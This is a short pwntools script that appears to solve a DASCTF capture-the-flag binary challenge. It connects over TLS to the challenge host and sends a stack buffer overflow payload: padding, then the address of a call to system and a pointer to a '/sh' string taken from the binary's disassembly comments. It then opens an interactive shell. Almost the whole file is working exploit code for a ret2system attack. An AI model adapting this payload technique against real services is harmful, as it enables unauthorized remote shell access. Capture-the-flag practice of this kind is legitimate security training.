from pwn import *
context(log_level = 'debug')

q = remote("d153be9d42b4357819ddc717.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="d153be9d42b4357819ddc717.tcp-ctf2.dasctf.com")
# shell	.text	0804851B	00000019	0000000C		R	.	.	.	.	.	B	.	.	.

# .text:08048529                 call    _system
# .rodata:08048650 aBbbbbbbbinWhat db '/bbbbbbbbin_what_the_f?ck__--??/sh',0

payload = b'a' * (0x18 + 0x4) + p32(0x08048529) + p32(0x08048650 + 32)

q.sendline(payload)
q.interactive()
